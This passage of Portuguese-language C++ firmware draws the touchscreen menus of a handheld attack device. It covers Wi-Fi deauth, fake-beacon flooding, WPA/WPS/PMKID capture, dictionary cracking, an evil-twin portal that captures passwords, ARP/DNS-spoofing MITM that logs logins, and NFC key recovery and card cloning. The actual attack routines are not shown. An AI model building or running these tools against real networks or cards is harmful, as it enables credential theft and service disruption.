  snprintf(t, sizeof t, "%d", apCanal); escreve(F_P, "canal", 168, 24, MUDO); direita(F_G, t, 308, 23, TEXTO);
  IPAddress ip = WiFi.softAPIP(); snprintf(t, sizeof t, "%u.%u.%u.%u", (unsigned)ip[0], (unsigned)ip[1], (unsigned)ip[2], (unsigned)ip[3]); escreve(F_P, "IP", 168, 54, MUDO); direita(F_G, apLigado ? t : "-", 308, 53, TEXTO);
  snprintf(t, sizeof t, "%s / %u", portalRodando ? "ativo" : "parado", (unsigned)(apLigado ? WiFi.softAPgetStationNum() : 0)); escreve(F_P, "portal/clientes", 168, 84, MUDO); direita(F_G, t, 308, 83, TEXTO);
  if (apLigado && ms - apAnimInicio < 1200) { escreve(F_P, "iniciando", 12, 112, MUDO); int f = (ms - apAnimInicio) / 120 % 4; for (int i = 0; i < 3; i++) bloco(108 + i * 12, 114, 6, 6, i == f ? TEXTO : BORDA); }
  else if (portalErro[0]) escreve(F_P, portalErro, 12, 112, OLHO, 296);
  else if (credErro[0]) escreve(F_P, credErro, 12, 112, OLHO, 296);
  else if (deauthErro) escreve(F_P, "deauth: erro no driver", 12, 112, OLHO, 296);
  else {
    EventoAp e; bool tem = false; portENTER_CRITICAL(&eventosMux); if (eventoQtd) { e = eventosAp[(eventoPos + MAX_EVENTOS_AP - 1) % MAX_EVENTOS_AP]; tem = true; } portEXIT_CRITICAL(&eventosMux);
    if (tem && e.conectou == 2) snprintf(t, sizeof t, "último: senha capturada");
    else if (tem) snprintf(t, sizeof t, "último: %c %02X:%02X:%02X:%02X:%02X:%02X", e.conectou ? '+' : '-', e.mac[0], e.mac[1], e.mac[2], e.mac[3], e.mac[4], e.mac[5]); else snprintf(t, sizeof t, "último: nenhum");
    escreve(F_P, t, 12, 112, TEXTO, 296);
  }
  snprintf(t, sizeof t, "%s >", evilDireto ? nomePainel(painelSocial) : PORTAL_TEMAS[portalTema].nome);
  acao({8, 150, 150, 32}, t, B_PORTAL_TEMA, MUDO); acao({162, 150, 150, 32}, "Credenciais", B_CREDENCIAS, C_WIFI);
  acao({8, 196, 304, 36}, apLigado ? "parar" : "iniciar", B_AP_INICIA, C_WIFI);
}
static void desenhaWifi(uint32_t ms) {
  if (wifiEscolha == 1) cabP("Deauth: rede");
  else if (wifiEscolha == 2) cabP("Captura: rede");
  else {
    bool con = wifiConectado(); char titulo[48];
    if (con) snprintf(titulo, sizeof titulo, "Wi-Fi · %s", wifiSsidAtual());
    else snprintf(titulo, sizeof titulo, "Wi-Fi");
    cabP(titulo);
  }
  bool ap = !procurando && apertado == B_ATUALIZA;
  icone(I_ATUALIZA, 300, 2, 1, ap ? TEXTO : procurando ? APAGADO : MUDO); if (!procurando) botoes.push_back({{286, 0, 34, 18}, B_ATUALIZA});
  if (procurando) { if (!fora(RADAR.x, RADAR.y, RADAR.w, RADAR.h)) ondas(ms);  centro(F_G, "farejando redes…", 160, 150, TEXTO); }
  else if (redes.empty() || !redesVisiveis()) {  centro(F_G, falhou ? "a busca falhou" : redes.empty() ? "nenhuma rede por perto" : "nada neste filtro", 160, 150, TEXTO); }
  else {
    char t[24]; snprintf(t, sizeof t, "%u rede%s", (unsigned)redesVisiveis(), redesVisiveis() > 1 ? "s" : ""); direita(F_P, t, 282, 3, MUDO);
    for (int i = 0; i < POR_PAG && pagina * POR_PAG + i < redesVisiveis(); i++) {
      const Rede &r = *redeVisivel(pagina * POR_PAG + i); int y = 24 + i * 48, n = r.sinal >= -55 ? 4 : r.sinal >= -67 ? 3 : r.sinal >= -78 ? 2 : 1;
      botoes.push_back({{8, y, 304, 48}, B_REDE + i}); if (apertado == B_REDE + i) bloco(8, y, 304, 47, PAINEL);
      bool temChave = credencialDo(r.nome.c_str()) != nullptr;
      escreve(F_G, r.nome.c_str(), 12, y + 6, TEXTO, temChave ? 248 : 252); if (temChave) desenhaChave(294, y + 5, OLHO);
      bool conectada = redeConectada(r.nome.c_str());
      if (conectada) escreve(F_P, "conectada", 12, y + 26, OK);
      else {
        escreve(F_P, rotuloSeg(r.seg), 12, y + 26, r.fechada ? MUDO : OLHO);
        if (r.wps) { escreve(F_P, "WPS", 84, y + 26, C_AJUSTES); }
      }
      snprintf(t, sizeof t, "%d dBm", r.sinal); escreve(F_P, t, 220, y + 26, MUDO);
      for (int q = 0; q < 4; q++) bloco(286 + q * 6, y + 32 - q * 5, 4, 6 + q * 5, q < n ? TEXTO : BORDA); bloco(12, y + 47, 296, 1, BORDA);
    }
  }
  char m[24]; snprintf(m, sizeof m, "mais %d/%d", pagina + 1, paginas());
  static const char *FILTROS[] = {"todas", "abertas", "WPS", "WPA3"};
  acao({8, 196, 150, 40}, procurando ? "buscando" : FILTROS[filtroRedes], B_FILTRO, C_WIFI, !procurando); acao({162, 196, 150, 40}, m, B_MAIS, C_WIFI, !procurando && paginas() > 1);
}
static void desenhaWifiDeauth(uint32_t ms) {
  char t[72]; cabP("Desconectar aparelhos", "deauth");
  if (!wifiAlvoOk) { centro(F_G, "escolha uma rede", 160, 96, TEXTO); centro(F_P, "volte e selecione o alvo", 160, 122, MUDO); return; }
  centro(F_G, wifiAlvoSsid, 160, 34, TEXTO);
  snprintf(t, sizeof t, "canal %u · %02X:%02X:%02X:%02X:%02X:%02X", (unsigned)wifiAlvoCanal, wifiAlvoBssid[0], wifiAlvoBssid[1], wifiAlvoBssid[2], wifiAlvoBssid[3], wifiAlvoBssid[4], wifiAlvoBssid[5]);
  centro(F_P, t, 160, 58, MUDO);
  if (wifiAtivo) {
    snprintf(t, sizeof t, "enviando desconexões · %lu quadros", (unsigned long)deauthTotal); centro(F_G, t, 160, 96, TEXTO);
    centro(F_P, "interrompe os aparelhos ligados ao alvo", 160, 120, MUDO);
  } else if (deauthErro) { snprintf(t, sizeof t, "erro no driver: %d", deauthErro); centro(F_P, t, 160, 100, OLHO); }
  else { centro(F_P, "inicia para desconectar os aparelhos", 160, 96, MUDO); centro(F_P, "do ponto de acesso escolhido", 160, 116, MUDO); }
  acao({8, 196, 304, 40}, wifiAtivo ? "parar" : "iniciar ataque", B_WIFI_INICIA, wifiAtivo ? OLHO : C_WIFI);
}
static void desenhaWifiBeacon(uint32_t ms) {
  char t[64]; cabP("Criar várias redes falsas", "beacon");
  centro(F_G, "Redes falsas abertas", 160, 40, TEXTO);
  centro(F_P, "anuncia nomes falsos nos canais 1-13", 160, 64, MUDO);
  if (wifiAtivo) {
    snprintf(t, sizeof t, "canal %u · %lu beacons", (unsigned)wifiCanal, (unsigned long)wifiTotal); centro(F_G, t, 160, 100, TEXTO);
    if (wifiUltSsid[0]) { snprintf(t, sizeof t, "SSID: %s", wifiUltSsid); centro(F_P, t, 160, 124, MUDO); }
  } else centro(F_P, "espalha nomes de redes que não existem", 160, 100, MUDO);
  if (wifiErro) { snprintf(t, sizeof t, "aviso do driver: %d", wifiErro); centro(F_P, t, 160, 148, OLHO); }
  acao({8, 196, 304, 40}, wifiAtivo ? "parar" : "iniciar ataque", B_WIFI_INICIA, wifiAtivo ? OLHO : C_WIFI);
}
static void desenhaWifiProbes(uint32_t ms) {
  char t[64]; cabP("Ver redes procuradas", "probes");
  ProbeVisto copia[PROBE_MAX]; uint8_t q; uint32_t tot;
  portENTER_CRITICAL(&probeMux); q = probeQtd; tot = probeTotal; memcpy(copia, probeVistos, sizeof copia); portEXIT_CRITICAL(&probeMux);
  if (wifiAtivo) { snprintf(t, sizeof t, "%u aparelhos · %lu pedidos · canal %u", q, (unsigned long)tot, (unsigned)wifiCanal); centro(F_P, t, 160, 24, TEXTO); }
  else centro(F_P, "mostra quais redes os aparelhos procuram", 160, 24, MUDO);
  int pag = max(1, ((int)q + 1) / 2); if (pagina >= pag) pagina = 0;
  int mostrados = min(2, max(0, (int)q - pagina * 2));
  for (int i = 0; i < mostrados; i++) {
    const ProbeVisto &v = copia[q - 1 - (pagina * 2 + i)]; int y = 46 + i * 40;
    if (v.ssid[0]) escreve(F_G, v.ssid, 12, y, TEXTO, 296); else escreve(F_G, "nome de rede oculto", 12, y, MUDO);
    snprintf(t, sizeof t, "%02X:%02X:%02X:%02X:%02X:%02X", v.mac[0], v.mac[1], v.mac[2], v.mac[3], v.mac[4], v.mac[5]);
    escreve(F_P, t, 12, y + 16, MUDO, 296);
    bloco(12, y + 33, 296, 1, BORDA);
  }
  if (wifiAtivo && !q) centro(F_P, "aguardando pedidos…", 160, 130, MUDO);
  acao({8, 198, pag > 1 ? 196 : 304, 38}, wifiAtivo ? "parar" : "iniciar observação", B_WIFI_INICIA, wifiAtivo ? OLHO : C_WIFI);
  if (pag > 1) rodapePagina(pagina, pag, B_MAIS);
}
static void desenhaWifiHandshake(uint32_t ms) {
  char t[96]; bool wpsAlvo = wifiAlvoOk && wifiAlvoWps; cabP("Captura WPA/WPS", "WPA/WPS");
  if (hsEscolhaModo && !wifiAtivo) {
    textoQuebradoPalavras(F_P, "Selecione uma rede para captura ativa ou observe o tráfego sem enviar deauth.", 12, 40, 296, 4, 16, MUDO);
    acao({8, 198, 148, 38}, "selecionar rede", B_CAPTURA_ALVO, C_WIFI);
    acao({164, 198, 148, 38}, "escuta passiva", B_CAPTURA_PASSIVA, C_WIFI); return;
  }
  if (wifiAlvoOk) {
    if (wifiAlvoSinal != -128) snprintf(t, sizeof t, "%s · %d dBm", wifiAlvoSsid, wifiAlvoSinal); else snprintf(t, sizeof t, "%s", wifiAlvoSsid);
    centro(F_P, t, 160, 26, MUDO);
  }
  uint8_t mask, pendentes; uint16_t wmask; uint32_t tot, wps, descartados, salvos = hsSalvos; bool fim;
  portENTER_CRITICAL(&hsMux);
  mask = wifia::mascaraHandshake(hsProg, wifia::PROGRESSO_CLIENTES); wmask = wifia::mascaraWps(hsWpsProg, wifia::PROGRESSO_CLIENTES);
  pendentes = hsFilaN; tot = hsTotal; wps = hsWps; descartados = hsDescartados; fim = hsConcluido; portEXIT_CRITICAL(&hsMux);
  if (wifiAtivo) {
    if (fim) centro(F_G, descartados ? "concluída · quadros perdidos" : "captura completa · finalizando", 160, 48, descartados ? OLHO : OK);
    else if (hsSemWpsAviso) centro(F_G, "sem resposta WPS", 160, 48, OLHO);
    else if (wpsAlvo) { snprintf(t, sizeof t, "deauth %u/40 · captura WPS", (unsigned)hsAutoDeauth); centro(F_G, t, 160, 48, TEXTO); }
    else centro(F_G, wifiAlvoOk ? "ativa · deauth + captura" : "ativa · escuta passiva", 160, 48, TEXTO);
  }
  else if (fim) {
    bool pendente = hsFila && pendentes;
    const char *estado = descartados ? "concluída · quadros perdidos" : pendente ? (hsFalhaSalva ? "concluída · fila sem salvar" : "concluída · salvando…") : "concluída · salva no pendrive";
    centro(F_G, estado, 160, 48, descartados || (pendente && hsFalhaSalva) ? OLHO : pendente ? TEXTO : OK);
  } else centro(F_G, "pronta para capturar", 160, 48, TEXTO);
  snprintf(t, sizeof t, "canal %u · WPS %lu · %lu quadros · %lu salvos", (unsigned)(wifiAtivo ? wifiCanal : wifiAlvoCanal), (unsigned long)wps, (unsigned long)tot, (unsigned long)salvos);
  centro(F_P, t, 160, 70, MUDO);
  snprintf(t, sizeof t, "M1:%s M2:%s M3:%s M4:%s", mask & 1 ? "sim" : "-", mask & 2 ? "sim" : "-", mask & 4 ? "sim" : "-", mask & 8 ? "sim" : "-");
  centro(F_G, t, 160, 92, TEXTO);
  snprintf(t, sizeof t, "WPS M1:%s M2:%s M3:%s", wmask & 1 ? "sim" : "-", wmask & 2 ? "sim" : "-", wmask & 4 ? "sim" : "-");
  centro(F_G, t, 160, 110, wmask == 3 ? C_AJUSTES : wpsAlvo ? OLHO : TEXTO);
  uint8_t linha = 0;
  for (uint8_t k = 0; k < eventosBuffer.qtd && linha < 3; k++) {
    const eventos::Item &e = *eventos::recente(eventosBuffer, k);
    const char *prefixo = "Captura:"; if (strncmp(e.texto, prefixo, 8)) continue;
    const char *texto = e.texto + 8; while (*texto == ' ') texto++;
    escreve(F_P, texto, 8, 134 + linha * 16, linha ? MUDO : TEXTO, 304); linha++;
  }
  if (!linha) centro(F_P, wmask & 4 ? "WSC público em wsc.jsonl · AuthKey ausente" : "Pixie exige sessão Reaver/Bully + AuthKey", 160, 150, MUDO);
  acao({8, 198, 304, 38}, wifiAtivo ? "parar" : wifiAlvoOk ? "iniciar captura ativa" : "iniciar captura", B_WIFI_INICIA, wifiAtivo ? OLHO : C_WIFI);
}
static void desenhaWifiPmkid(uint32_t ms) {
  (void)ms; char t[96]; cabP("PMKID ativo", "WPA2");
  if (!wifiAlvoOk) { centro(F_G, "escolha uma rede WPA2", 160, 94, TEXTO); centro(F_P, "o alvo precisa usar PSK/CCMP", 160, 120, MUDO); return; }
  centro(F_G, wifiAlvoSsid, 160, 30, TEXTO);
  snprintf(t, sizeof t, "canal %u · tentativa %u/%u", (unsigned)wifiAlvoCanal, (unsigned)pmkidFluxo.tentativa, (unsigned)pmkidFluxo.maxTentativas);
  centro(F_P, t, 160, 52, MUDO);
  const char *estado = "pronto para solicitar PMKID";
  if (wifiAtivo) {
    if (pmkidFluxo.estado == wifia::PMKID_AGUARDA_AUTH) estado = "autenticando no alvo";
    else if (pmkidFluxo.estado == wifia::PMKID_AGUARDA_ASSOC) estado = "associando ao alvo";
    else if (pmkidFluxo.estado == wifia::PMKID_AGUARDA_M1) estado = "aguardando M1 com PMKID";
    else if (pmkidFluxo.estado == wifia::PMKID_FALHOU) estado = "alvo não respondeu com PMKID";
  } else if (pmkidFluxo.estado == wifia::PMKID_FALHOU) estado = "alvo não respondeu com PMKID";
  else if (hsConcluido) estado = "PMKID capturado e salvo";
  else if (wifiErro) estado = "falha no rádio ou na captura";
  centro(F_G, estado, 160, 86, hsConcluido ? OK : wifiErro || pmkidFluxo.estado == wifia::PMKID_FALHOU ? OLHO : TEXTO);
  centro(F_P, "autenticação + associação, sem deauth", 160, 112, MUDO);
  snprintf(t, sizeof t, "%lu quadros EAPOL · %lu salvos", (unsigned long)hsTotal, (unsigned long)hsSalvos);
  centro(F_P, t, 160, 134, MUDO);
  acao({8, 198, 304, 38}, wifiAtivo ? "parar" : "iniciar PMKID ativo", B_WIFI_INICIA, wifiAtivo ? OLHO : C_WIFI);
}
static void desenhaDicionario() {
  char t[112]; cabP("Dicionário WPA", "dicionário");
  if (!dic) {
    textoQuebradoPalavras(F_P, "Lê verif.txt e dicionario.txt em /cyberdeck/credenciais no pendrive.", 12, 36, 296, 3, 16, MUDO);
    if (dicEstado == DIC_ERRO) { centro(F_G, "não foi possível iniciar", 160, 104, OLHO); centro(F_P, dicFalha, 160, 126, OLHO); }
    else centro(F_P, "uma senha por linha; somente WPA/WPA2-PSK", 160, 112, MUDO);
    acao({8, 198, 304, 38}, "iniciar verificação", B_DIC_INICIA, C_WIFI); return;
  }
  if (!dic->alvo.valido) {
    centro(F_G, "alvo não carregado", 160, 44, OLHO);
    textoQuebradoPalavras(F_P, dicFalha, 12, 80, 296, 3, 16, OLHO);
    acao({8, 198, 304, 38}, "nova verificação", B_DIC_INICIA, C_WIFI); return;
  }
  char ssid[33]; memcpy(ssid, dic->alvo.ssid, dic->alvo.ssidLen); ssid[dic->alvo.ssidLen] = 0;
  for (uint8_t i = 0; i < dic->alvo.ssidLen; i++) if ((uint8_t)ssid[i] < 0x20) ssid[i] = '.';
  centro(F_G, ssid, 160, 30, TEXTO);
  centro(F_P, dic->alvo.ehMic ? "evidência: handshake M1/M2" : "evidência: PMKID", 160, 50, MUDO);
  const char *estado = dicEstado == DIC_TESTANDO ? "testando candidatos" : dicEstado == DIC_ENCONTROU ? "senha encontrada" : dicEstado == DIC_ESGOTADO ? "fim do dicionário; sem senha" : "falha na verificação";
  if (dicEstado == DIC_ENCONTROU) {
    centro(F_G, estado, 160, 78, OK);
    snprintf(t, sizeof t, "senha: %s", dicMostra ? dic->senha : "********");
    textoQuebradoPalavras(F_P, t, 12, 100, 296, 3, 15, OK);
    acao({212, 158, 100, 28}, dicMostra ? "ocultar" : "mostrar", B_DIC_MOSTRA, C_WIFI);
    acao({8, 198, 304, 38}, "nova verificação", B_DIC_INICIA, C_WIFI); return;
  }
  centro(F_G, estado, 160, 80, dicEstado == DIC_ERRO ? OLHO : TEXTO);
  snprintf(t, sizeof t, "%lu testadas · %lu ignoradas", (unsigned long)dic->cursor.candidatos, (unsigned long)dic->cursor.descartados);
  centro(F_P, t, 160, 102, MUDO);
  snprintf(t, sizeof t, "%lu/%lu bytes", (unsigned long)dic->offset, (unsigned long)dic->bytes);
  centro(F_P, t, 160, 120, MUDO);
  if (dicEstado == DIC_ERRO) textoQuebradoPalavras(F_P, dicFalha, 12, 138, 296, 2, 15, OLHO);
  acao({8, 198, 304, 38}, dicEstado == DIC_TESTANDO ? "parar" : "nova verificação", B_DIC_INICIA, dicEstado == DIC_TESTANDO ? OLHO : C_WIFI);
}
// ---------- conectar Wi-Fi manual e teclado na tela
static const char *TECLADOS[3][4] = {
  {"1234567890", "qwertyuiop", "asdfghjkl-", "zxcvbnm._?"},
  {"1234567890", "QWERTYUIOP", "ASDFGHJKL-", "ZXCVBNM._?"},
  {"1234567890", "!@#$%^&*()", "-_+=/:;,.?", "[]{}|\\<>\"'"},
};
static void campoBotao(Ret r, const char *txt, const char *vazio, int id) {
  bool ap = apertado == id; chapa(r.x, r.y, r.w, r.h, ap ? TEXTO : PAINEL, ap ? TEXTO : MUDO, 6);
  escreve(F_G, txt[0] ? txt : vazio, r.x + 10, r.y + (r.h - 17) / 2, ap ? FUNDO : txt[0] ? TEXTO : MUDO, r.w - 20);
  botoes.push_back({r, id});
}
static void desenhaWifiConecta() {
  char t[96];
  bool con = wifiConectado();
  bool queda = conQueda || (otawifi::modoEstacao && otawifi::estacaoQueda);
  if (con) {
    cabP("Wi-Fi conectado");
    centro(F_G, wifiSsidAtual(), 160, 30, TEXTO);
    snprintf(t, sizeof t, "IP %s", wifiIpAtual()); centro(F_P, t, 160, 58, MUDO);
    snprintf(t, sizeof t, "MAC %02X:%02X:%02X:%02X:%02X:%02X", wifimac::atual[0], wifimac::atual[1], wifimac::atual[2], wifimac::atual[3], wifimac::atual[4], wifimac::atual[5]);
    centro(F_P, t, 160, 78, MUDO);
    acao({8, 104, 304, 32}, "Operações na rede", B_LEITURA_ABRE, C_WIFI);
    acao({8, 150, 304, 32}, "Interceptar tráfego (MITM)", B_MITM_ABRE, OLHO);
    acao({8, 196, 304, 36}, "desconectar", B_CONECTA_INICIA, OLHO);
    return;
  }
  if (queda) {
    cabP("Wi-Fi caiu");
    centro(F_G, conQueda ? conSsid : otawifi::estacaoSsid, 160, 44, TEXTO);
    centro(F_G, "reconectando…", 160, 80, C_AJUSTES);
    centro(F_P, "a conexão é retomada sozinha", 160, 108, MUDO);
    acao({8, 196, 304, 38}, "desconectar", B_CONECTA_INICIA, OLHO);
    return;
  }
  if (otawifi::modoEstacao && otawifi::iniciandoEstacao) {
    cabP("Conectar Wi-Fi");
    centro(F_G, "conectando…", 160, 48, TEXTO);
    centro(F_P, otawifi::estacaoSsid, 160, 78, MUDO);
    centro(F_P, "Monitor WiFi aguardando a rede", 160, 104, APAGADO);
    acao({8, 196, 304, 38}, "cancelar", B_CONECTA_INICIA, OLHO);
    return;
  }
  cabP("Conectar Wi-Fi");
  escreve(F_P, "SSID", 12, 24, MUDO); campoBotao({8, 38, 304, 30}, conSsid, "toque para digitar", B_CAMPO_SSID);
  escreve(F_P, "senha", 12, 74, MUDO); campoBotao({8, 88, 304, 30}, conSenha, "toque para digitar", B_CAMPO_SENHA);
  if (conEstado == CON_CONECTANDO) {
    centro(F_G, "conectando…", 160, 132, TEXTO);
    centro(F_P, conSsid, 160, 152, MUDO);
  } else if (conEstado == CON_FALHOU) {
    const char *e = conErro == 1 ? "informe o SSID" : conErro == 2 ? "rede não encontrada" : conErro == 3 ? "senha recusada" : conErro == 5 ? "falha no MAC aleatório" : conErro == 6 ? "conexão caiu" : "não conectou (15 s)";
    centro(F_G, "falhou", 160, 132, OLHO); centro(F_P, e, 160, 152, MUDO);
  } else {
    centro(F_P, "digite a rede e a senha", 160, 132, MUDO);
    centro(F_P, "ou use uma credencial capturada", 160, 152, MUDO);
  }
  acao({8, 196, 304, 36}, conEstado == CON_CONECTANDO ? "cancelar" : "conectar", B_CONECTA_INICIA,
       conEstado == CON_CONECTANDO ? OLHO : C_WIFI, conSsid[0] != 0 || conEstado == CON_CONECTANDO);
}
static void desenhaMitm() {
  char t[192];
  if (mitmConfirma) {
    snprintf(t, sizeof t, "alvo: %s\nrede: %s\ndomínio: %s\nIP falso: %s", mitmAlvoTxt, wifiSsidAtual(), mitmDominio, mitmIpTxt);
    confirmarAcao(redetexto::T[redetexto::T_CONFIRMA], t, redetexto::I[redetexto::I_RISCO_ATAQUE], B_MITM_CONFIRMA, mitmAlvoTxt[0]);
    return;
  }
  telaCabecalho(redetexto::T[redetexto::T_MITM], C_WIFI);
  if (mitmResumoMostra && !mitmEtapa) {
    centro(F_G, "resumo da sessão", 160, 26, OK);
    snprintf(t, sizeof t, "alvo %s · tx %lu", mitmResumoAlvo, (unsigned long)mitmResumoTx); centro(F_P, t, 160, 52, TEXTO);
    snprintf(t, sizeof t, "DNS %lu · falsos %lu · HTTP %lu", (unsigned long)mitmResumoDns, (unsigned long)mitmResumoFalsos, (unsigned long)mitmResumoHttp); centro(F_P, t, 160, 72, TEXTO);
    snprintf(t, sizeof t, "logins %lu · descartes %lu", (unsigned long)mitmResumoCreds, (unsigned long)mitmResumoDesc); centro(F_P, t, 160, 92, TEXTO);
    if (mitmResumoErro[0]) textoQuebradoPalavras(F_P, mitmResumoErro, 12, 118, 296, 2, 15, OLHO);
    else if (mitmResumoPend) centro(F_P, "salvando evidências…", 160, 122, MUDO);
    else centro(F_P, "evidências salvas no pendrive", 160, 122, OK);
    acao({8, 198, 148, 38}, "dados", B_MITM_DADOS, C_WIFI);
    acao({164, 198, 148, 38}, "configurar", B_MITM_CONFIG, C_WIFI); return;
  }
  if (!wifiConectado()) { telaErro(redetexto::I[redetexto::I_WIFI_CAIU], "ver conexão", B_CONECTA); return; }
  if (mitmEtapa == 2) { telaErro(mitmErroTexto(), "revisar dados", B_MITM_CONFIG); return; }
  if (!mitmEtapa) {
    blocoExplicacao(redetexto::I[redetexto::I_MITM], redetexto::I[redetexto::I_MITM_RISCO]);
    mitmSugereAlvo();
    snprintf(t, sizeof t, "IP local: %s", wifiIpAtual()); centro(F_G, t, 160, 86, TEXTO);
    IPAddress g = WiFi.gatewayIP(); snprintf(t, sizeof t, "gateway: %u.%u.%u.%u", g[0], g[1], g[2], g[3]); centro(F_G, t, 160, 110, TEXTO);
    if (mitmAlvoTxt[0]) snprintf(t, sizeof t, "alvo sugerido: %s", mitmAlvoTxt);
    else snprintf(t, sizeof t, "alvo: aguarde o reconhecimento");
    centro(F_P, t, 160, 134, MUDO);
    acao({8, 198, 196, 38}, "configurar", B_MITM_CONFIG, C_WIFI);
    acao({212, 198, 100, 38}, "dados", B_MITM_DADOS, C_WIFI);
    return;
  }
  escreve(F_P, "aparelho alvo", 12, 24, MUDO); campoBotao({8, 38, 304, 28}, mitmAlvoTxt, "ex.: 192.168.1.50", B_MITM_ALVO);
  escreve(F_P, "site a redirecionar", 12, 72, MUDO); campoBotao({8, 86, 304, 28}, mitmDominio, "lab.test", B_MITM_DOMINIO);
  escreve(F_P, "endereço falso", 12, 120, MUDO); campoBotao({8, 134, 304, 28}, mitmIpTxt, "ex.: 192.168.1.20", B_MITM_IP);
  acao({8, 198, 304, 38}, "revisar", B_MITM_INICIA, OLHO, mitmAlvoTxt[0] && mitmDominio[0] && mitmIpTxt[0]);
}
static void desenhaMitmAtivo() {
  telaCabecalho(redetexto::T[redetexto::T_MITM], OLHO); char t[120];
  if (mitmEstado == MITM_RESTAURANDO) {
    centro(F_G, redetexto::I[redetexto::I_RESTAURANDO], 160, 54, OLHO);
    snprintf(t, sizeof t, "alvo: %s", mitmAlvoTxt); centro(F_P, t, 160, 88, MUDO);
    centro(F_P, "aguarde a limpeza da rede", 160, 118, TEXTO); return;
  }
  if (mitmEstado == MITM_PARADO) {
    telaErro(mitmErroTexto(), mitmErro == 7 ? "ver conexão" : "tentar de novo", mitmErro == 7 ? B_CONECTA : B_MITM_ABRE); return;
  }
  centro(F_G, mitmEstado == MITM_RESOLVENDO ? "resolvendo endereços…" : "MITM ativo", 160, 30, mitmEstado == MITM_ATIVO ? OLHO : TEXTO);
  snprintf(t, sizeof t, "alvo %s · MAC%s%s", mitmAlvoTxt, mitmTemAlvo ? " ok" : "…", mitmTemGw ? "/gw ok" : "/gw…"); centro(F_P, t, 160, 52, MUDO);
  snprintf(t, sizeof t, "tx %lu · descartes %lu", (unsigned long)mitmEnviados, (unsigned long)mitmDescartados); centro(F_P, t, 160, 74, TEXTO);
  snprintf(t, sizeof t, "DNS %lu · falsos %lu", (unsigned long)mitmDns, (unsigned long)mitmDnsFalsos); centro(F_P, t, 160, 94, TEXTO);
  snprintf(t, sizeof t, "HTTP %lu · logins %lu", (unsigned long)mitmHttp, (unsigned long)mitmCreds); centro(F_P, t, 160, 114, TEXTO);
  if (mitmUltDns[0]) { snprintf(t, sizeof t, "DNS: %s", mitmUltDns); centro(F_P, t, 160, 136, MUDO); }
  if (mitmUltHttp[0]) { snprintf(t, sizeof t, "HTTP: %s", mitmUltHttp); centro(F_P, t, 160, 154, MUDO); }
  acao({8, 198, 88, 38}, "parar", B_MITM_PARA, OLHO);
  acao({104, 198, 208, 38}, "parar e ver dados", B_MITM_DADOS, C_WIFI);
}
static void desenhaTeclado() {
  cabP(tecTitulo);
  const char *txt = tecAlvo ? tecAlvo : "";
  char vis[100]; snprintf(vis, sizeof vis, "%s_", txt);
  chapa(8, 24, 304, 26, PAINEL, BORDA, 6);
  if (txt[0]) {
    const char *p = vis; while (*p && largura(F_G, p) > 288) p++;
    escreve(F_G, p, 14, 29, TEXTO, 292);
  } else escreve(F_P, "toque nas teclas", 14, 32, MUDO, 292);
  for (int r = 0; r < 4; r++) for (int c = 0; c < 10; c++) {
    int id = B_TECLA + r * 10 + c, x = 8 + c * 30, y = 60 + r * 32;
    char k[2] = {TECLADOS[tecModo][r][c], 0}; bool ap = apertado == id;
    chapa(x, y, 28, 30, ap ? TEXTO : PAINEL, ap ? TEXTO : BORDA, 4);
    centro(F_G, k, x + 14, y + 6, ap ? FUNDO : TEXTO);
    botoes.push_back({{x, y, 28, 30}, id});
  }
  static const char *MODO[] = {"abc", "ABC", "123"};
  acao({8, 196, 56, 30}, MODO[tecModo], B_TECLA_MODO, C_WIFI);
  acao({68, 196, 104, 30}, "espaço", B_TECLA_ESPACO, C_WIFI);
  acao({176, 196, 84, 30}, "apagar", B_TECLA_APAGA, MUDO);
  acao({264, 196, 48, 30}, "ok", B_TECLA_OK, OK);
}
// ---------- telas do modulo NFC (guardar para clonar)
static const Ret NFC_OLHO = {90, 46, 150, 70}, NFC_PROG = {0, 110, 320, 84};
static void desenhaNfcModulos() {
  static const ItemCat IT[] = {
    {"Identificar", "lê e identifica", nullptr, B_NFC_ESCANEA, 0, 0},
    {"Ler MIFARE", "lê um MIFARE", nullptr, B_NFC_CLASSIC, 0, 0},
    {"Ler NTAG", "lê uma NTAG", nullptr, B_NFC_NTAG, 0, 0},
    {"Cartões salvos", "dados/clonar/apagar", "pen", B_NFC_CLONE, 0, 0},
    {"Gravar etiqueta", "URL/texto/vCard", nullptr, B_NFC_GRAVA, 0, 0},
    {"Emular cartão", "emula um salvo", nullptr, B_NFC_EMULA, 0, 0},
    {"Descobrir chaves", "Darkside", nullptr, B_NFC_DARKSIDE, 1, 1},
    {"Trocar UID", "muda o UID Gen1a", nullptr, B_NFC_UID, 1, 1},
  };
  desenhaGradeCat("NFC", IT, 8);
}
static void desenhaNfcLeitura() {
  cabeca("Ler cartões", C_NFC);
  acao({8, 54, 304, 42}, "Identificar qualquer cartão", B_NFC_ESCANEA, C_NFC);
  acao({8, 104, 304, 42}, "Ler MIFARE Classic", B_NFC_CLASSIC, C_NFC);
  acao({8, 154, 304, 42}, "Ler etiqueta NTAG", B_NFC_NTAG, C_NFC);
  centro(F_P, "mostra o conteúdo e guarda o que conseguir ler", 160, 214, MUDO);
}
static void desenhaNfcCriar() {
  cabeca("Criar e emular", C_NFC);
  acao({8, 62, 304, 48}, "Gravar etiqueta", B_NFC_GRAVA, C_NFC);
  acao({8, 126, 304, 48}, "Emular cartão", B_NFC_EMULA, C_NFC);
  centro(F_P, "crie um link, texto ou contato; ou imite um cartão", 160, 200, MUDO);
}
static void desenhaNfcAtaques() {
  cabeca("Ataques NFC", C_NFC);
  acao({8, 54, 304, 42}, "Descobrir chaves de acesso", B_NFC_DARKSIDE, OLHO);
  acao({8, 104, 304, 42}, "Copiar um cartão salvo", B_NFC_CLONE, OLHO);
  acao({8, 154, 304, 42}, "Trocar a identificação", B_NFC_UID, OLHO);
  centro(F_P, "trocar a identificação exige cartão Gen1a", 160, 214, MUDO);
}
static Tela nfcEscaneaOrigem = NFC_LER;
static Tela nfcVoltaLeitura() { return nfcEscaneaOrigem; }
static void desenhaNfcLista() {
  char t[36]; cabeca("Cartões salvos", C_NFC);
  if (!nfcOk && !nfcQtd) {
     escreve(F_G, "Leitor não", 150, 56, TEXTO); escreve(F_G, "encontrado", 150, 76, TEXTO);
    escreve(F_P, "VCC  3V3", 20, 126, MUDO); escreve(F_P, "GND  GND", 20, 148, MUDO);
    escreve(F_P, "SDA  IO8", 180, 126, MUDO); escreve(F_P, "SCL  IO9", 180, 148, MUDO);
    acao({8, 196, 304, 40}, "procurar de novo", B_ATUALIZA, C_NFC); return;
  }
  snprintf(t, sizeof t, "%u guardado%s", (unsigned)nfcQtd, nfcQtd == 1 ? "" : "s"); direita(F_P, t, 308, 3, MUDO);
